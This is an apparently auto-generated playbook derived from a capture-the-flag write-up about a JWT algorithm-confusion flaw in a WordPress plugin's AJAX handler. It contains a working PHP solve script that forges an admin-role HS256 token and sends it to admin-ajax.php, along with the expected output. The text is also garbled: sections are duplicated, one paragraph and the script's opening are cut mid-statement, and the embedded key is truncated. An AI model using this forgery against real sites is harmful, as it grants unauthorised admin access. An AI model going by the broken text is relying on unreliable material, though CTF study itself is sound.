# JustinWonkyTokens

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-339C3D6B4CEE6137`
> Repository: siunam321/CTF-Writeups
> Original path: Patchstack-WCUS-Capture-The-Flag/JustinWonkyTokens/README.md
> Source: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/Patchstack-WCUS-Capture-The-Flag/JustinWonkyTokens/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `jwt`
**Platform:** Unknown
**Difficulty:** 

## Description

28 solves / 271 points Overall difficulty for me (From 1-10 stars): ★★☆☆☆☆☆☆☆☆

## Concept

28 solves / 271 points Overall difficulty for me (From 1-10 stars): ★★☆☆☆☆☆☆☆☆

## Objective

Reproduce the documented solution for JustinWonkyTokens and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Enumeration
- Exploitation

## Tools

curl, file, openssl

## Phases

### enumeration: Enumeration

In this challenge, we can download a file: Throughout this writeup, I'll be using the local WordPress environment from Wordfence's Discord, with Xdebug installed and setup. After that, we can upload, install, and activate the plugin. After reading the source code, most of the files are boilerplate for WordPress plugin. The most important file is p-member-manager/p-member-manager.php. In the last 2 lines of this PHP script, 1 authenticated and unauthenticated AJAX action has been added into the A

```php
add_action('wp_ajax_nopriv_simple_jwt_handler', 'simple_jwt_handler');
add_action('wp_ajax_simple_jwt_handler', 'simple_jwt_handler');
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/Patchstack-WCUS-Capture-The-Flag/JustinWonkyTokens)-[2024.09.21|20:13:03(HKT)]
└> file attachment.zip 
attachment.zip: Zip archive data, at least v2.0 to extract, compression method=store
┌[siunam♥Mercury]-(~/ctf/Patchstack-WCUS-Capture-The-Flag/JustinWonkyTokens)-[2024.09.21|20:13:04(HKT)]
└> unzip attachment.zip 
Archive:  attachment.zip
   creating: p-member-manager/
  inflating: p-member-manager/LICENSE.txt  
  inflating: p-member-manager/README.txt  
   creating: p-member-manager/admin/
  [...]
   creating: p-member-manager/public/partials/
  inflating: p-member-manager/public/partials/p-member-manager-public-display.php  
  inflating: p-member-manager/uninstall.php
...
function simple_jwt_handler() {
    $flag = file_get_contents('/flag.txt');
    $privateKey = <REDACTED_SECRET>'/jwt.key');
    $publicKey = <<<EOD
    -----BEGIN PUBLIC KEY-----
    MIIBIjANBgkqhkiG9w0BAQEFAAOCAQ8AMIIBCgKCAQEAqXfQ7ExnjmPJbSwuFoxw
    3kuBeE716YM5uXirwUb0OWB5RfACAx9yulBQJorcQIUdeRf+YpkQU5U8h3jVyeqw
    HzjOjNjM00CVFeogTnueHoose7Jcdi/K3NyYcFQINui7b6cGab8hMl6SgctwZu1l
    G0bk0VcqgafWFqSfIYZYw57GYhMnfPe7OR0Cvv1HBCD2nWYilDp/Hq3WUkaMWGsG
    UBMSNpC2C/3CzGOBV8tHWAUA8CFI99d

### exploitation: Exploitation

Armed with above information, we can forge our JWT role claim to admin via algorithm confusion. To do so, we can use the following solve script to get the flag. solve.php Flag: <REDACTED_FLAG>

```php
"JWT", "alg" => "HS256"));
define("DATA", array("role" => "admin"));
define("HMAC_ALGORITHM", "SHA256");
define("AJAX_ENDPOINT", "/wp-admin/admin-ajax.php");
define("AJAX_ACTION", "simple_jwt_handler");

function urlSafeBase64Encode($input)
{
    return str_replace("=", "", strtr(base64_encode($input), "+/", "-_"));
}

function jsonEncode($input)
{
    $result = json_encode($input);
    if (json_last_error() !== JSON_ERROR_NONE) {
        throw new DomainException('JSON encoding error');
    }
    return $result;
}

function encodeToken($key)
{
    echo "[*] Forging a new JWT...\n";
    printf("[*] JWT header type: %s | algorithm: %s\n", HEADER["typ"], HEADER["alg"]);
    printf("[*] JWT payload claim role: %s\n", DATA["role"]);

    $segments = array(
        urlSafeBase64Encode(jsonEncode(HEADER)),
        urlSafeBase64Encode(jsonEncode(DATA))
    );
    $signingInput = implode('.', $segments);
    $signature = hash_hmac(HMAC_ALGORITHM, $signingInput, $key, true);
    $segments[] = urlSafeBase64Encode($signature);

    $token = <REDACTED_SECRET>'.', $segments));
    echo "[+] Generated new JWT: $token\n";
    return $token;
}

function getFlag($token, $baseUrl)
{
    echo "[*] Getting the flag...\n";
    $url = sprintf("%s%s?action=%s", $baseUrl, AJAX_ENDPOINT, AJAX_ACTION);
    $curl = curl_init();
    curl_setopt($curl, CURLOPT_URL, $url);
    curl_setopt($curl, CURLOPT_RETURNTRANSFER, 1);
    curl_setopt($curl, CURLOPT_COOKIE, "simple_jwt=$token");

    $responseText = curl_exec($curl);
    curl_close($curl);

    preg_match("/<REDACTED_FLAG>", $responseText, $flag);
    $flag = $flag[0];
    echo "[+] Flag: $flag";
}

function solve($baseUrl)
{
    $token = <REDACTED_SECRET>;
    getFlag($token, $baseUrl);
}

// $baseUrl = "http://localhost"; // for local testing
$baseUrl = "http://{target_ip}:9094";
solve($baseUrl);
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/Patchstack-WCUS-Capture-The-Flag/JustinWonkyTokens)-[2024.09.21|21:39:33(HKT)]
└> php solve.php
[*] Forging a new JWT...
[*] JWT header type: JWT | algorithm: HS256
[*] JWT payload claim role: admin
[+] Generated new JWT: eyJ0eXAiOiJKV1QiLCJhbGciOiJIUzI1NiJ9.eyJyb2xlIjoiYWRtaW4ifQ.ievL1zWpAum7Ap1JxwZkE4Njyv39ogqoFbzxpcnXMrM
[*] Getting the flag...
[+] Flag: <REDACTED_FLAG>

## Source

- Repository: `siunam321/CTF-Writeups`
- Path: `Patchstack-WCUS-Capture-The-Flag/JustinWonkyTokens/README.md`
- Commit: `da3d58ac75cd60100efc9c824c55750688cd238e`
- URL: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/Patchstack-WCUS-Capture-The-Flag/JustinWonkyTokens/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
